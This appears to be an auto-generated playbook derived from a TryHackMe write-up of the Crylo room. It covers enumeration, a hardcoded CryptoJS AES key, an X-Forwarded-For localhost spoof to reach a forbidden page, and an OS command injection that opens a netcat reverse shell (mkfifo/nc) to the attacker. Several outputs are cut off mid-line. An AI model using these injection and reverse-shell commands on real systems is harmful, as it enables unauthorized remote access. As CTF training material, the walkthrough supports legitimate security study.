# Crylo

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3E13F9C2640D41B4`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Crylo.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Crylo.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn about the CryptoJS library and JavaScript-based client-side encryption and decryption.

## Concept

Learn about the CryptoJS library and JavaScript-based client-side encryption and decryption.

## Objective

Reproduce the documented solution for Crylo and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Task 1 Enumeration
- Task 2 Injection
- Task 3 Encryption
- Task 4 Forbidden Bypass

## Tools

nmap, gobuster, dirb, burpsuite, sqlmap, curl, wget, netcat, python, file, exiftool, tcpdump, hashcat, nslookup, pycryptodome

## Phases

### enumeration: Task 1  Enumeration

Start Machine You have the IP address of your target. The goal is to find open ports and services to enumerate. Answer the questions below How many ports are open? Try using port scanner 2* What is the 403/forbidden web page? Try directory enumeration /debug*

**Expected:** ┌──(witty㉿kali)-[~]
└─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A -Pn
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Nmap? More like slowmap.🐢

[~] The config file is expected to be at "/home/witty/.rustscan.toml"
[~] Automatically increasing ulimit value to 5500.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open {target_ip}:22
Open {target_ip}:80
[~] Starting Script(s)
[>] Script to be run Some("nmap -vvv -p {{port}} {{ip}}")

Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times may be slower.
[~] Starting

### exploitation: Task 2  Injection

The goal is to find a way to bypass the login. Find the username and password. Answer the questions below What is the name of the first username? admin* What is the password for the above user? Brute-forcing is out of scope. trigger*

**Expected:** ┌──(witty㉿kali)-[~]
└─$ wget http://{target_ip}/static/images/404.png                      
--2023-08-11 15:00:01--  http://{target_ip}/static/images/404.png
Connecting to {target_ip}:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 2348467 (2.2M) [image/png]
Saving to: ‘404.png’

404.png              100%[=====================>]   2.24M   628KB/s    in 3.8s    

2023-08-11 15:00:05 (603 KB/s) - ‘404.png’ saved [2348467/2348467]

                                                                                   
┌──(witty㉿kali)-[~]
└─$ exiftool 404.png          
ExifTool Version Number         : 12.57
File Name                       : 404.png
Directory                       : .
File Size                       : 2.3 MB
File Modification Date/Time     : 2021:10:02 20:06:42-04:00
File Access Date/Time           : 2023:08:11 15:00:05-04:00
File Inode Change Date/Time     : 2023:08:11 15:00:05-04:00
File Permissions                : -rw-r--r--
File Type

### analysis: Task 3  Encryption

Find a way to bypass the 2FA PIN and login into the application. Answer the questions below Which library is used for encryption and decryption? CryptoJS* Which JSON parameter was used to validate the pin? pin_set* Which encryption method is used? AES*

Documented artifact:
function submitForm(oFormElement) {
    var xhr = new XMLHttpRequest();
    //xhr.responseType = 'json';
    xhr.onload = function() {
        var encryptedresp = xhr.responseText;
        var k = "8080808080808080";
        var key = CryptoJS.enc.Utf8.parse(k);
        var iv = CryptoJS.enc.Utf8.parse(k);
        var item = encryptedresp;
        var result = CryptoJS.AES.decrypt(item, key,
  {
      keySize: 128 / 4,
      iv: iv,
      mode: CryptoJS.mode.CBC,
      padding: CryptoJS.pad.Pkcs7
  })
        var result = result.toString(CryptoJS.enc.Utf8);
        //////////var jsonResponse = JSON.parse(xhr.responseText);
        var jsonResponse = JSON.parse(result);
        //alert(xhr.responseText);
        //var jsonResponse = xhr.responseText;
        console.log(jsonResponse);
        if (jsonResponse.pin_set == "true") {
            //Redirect to 2fa
            //window.location.replace("/2fa");
            //document.getElementsByClassName
            document.getElementById("loginid").style.display = "none";
            document.getElementById("enterpinid").style.display = "flex";
        } else if (jsonResponse.pin_set == "false") {
            //redirect to set pin

### exploitation: Task 4  Forbidden Bypass

Look at the response of the forbidden page after login and find a way to bypass it. Answer the questions below What extra header can be used to bypass the page? Check the IP spoof X-Forwarded-For* Which IP is allowed to access the page? 127.0.0.1*

**Expected:** go to /debug 

The page is for Local Users Only

like harder (using burp)

X-Forwarded-For:127.0.0.1

request: 

GET /debug HTTP/1.1

Host: {target_ip}

X-Forwarded-For:127.0.0.1

User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8

Accept-Language: en-US,en;q=0.5

Accept-Encoding: gzip, deflate

Connection: close

Cookie: username=admin; password=<REDACTED_SECRET>; csrftoken=ZvCgeGdgx0heHtChpzcLDbo3K9vb8sO69qZFaAnGlhdBVZy9cvVA13vfTMorJNF5; Token=<REDACTED_SECRET>; sessionid=ji86uvc7azkqlnzyi7terby5rfgqcsvv

Upgrade-Insecure-Requests: 1

response:

HTTP/1.1 200 OK

Server: nginx/1.18.0 (Ubuntu)

Date: Sun, 13 Aug 2023 20:40:27 GMT

Content-Type: text/html; charset=utf-8

Connection: close

X-Frame-Options: DENY

Vary: Cookie

X-Content-Type-Options: nosniff

Referrer-Policy: same-origin

Set-Cookie: csrftoken=ZvCgeGdgx0heHtChpzcLDbo3K9vb8sO69qZFaAnGlhdBVZy

### exploitation: Task 5  Exploitation

Exploit the web app to gain access to the machine and submit the flags. Answer the questions below What is the name of the vulnerability used to gain system access? Check for portswigger Issue Definitions OS Command Injection* What is the current system’s username? crylo* What is the user flag? <REDACTED_HASH>* Which user is part of the sudo group? anof* What is the password for the above user? @Pass123@666666666* What is the root flag? <REDACTED_HASH>* [[CVE-20

**Expected:** revshell

80 ; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc {target_ip} 1337 >/tmp/f

┌──(witty㉿kali)-[~]
└─$ rlwrap nc -lvnp 1337                                     
listening on [any] 1337 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 59280
bash: cannot set terminal process group (1185): Inappropriate ioctl for device
bash: no job control in this shell
crylo@crylo:~/Food/food$ id
id
uid=1001(crylo) gid=33(www-data) groups=33(www-data)
crylo@crylo:~/Food/food$ python3 -c "import pty; pty.spawn('/bin/bash')" || python -c "import pty; pty.spawn('/bin/bash')" || /usr/bin/script -qc /bin/bash /dev/null
=1000 && $1!="nobody" {print $1}'
getent pas

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Crylo.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Crylo.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
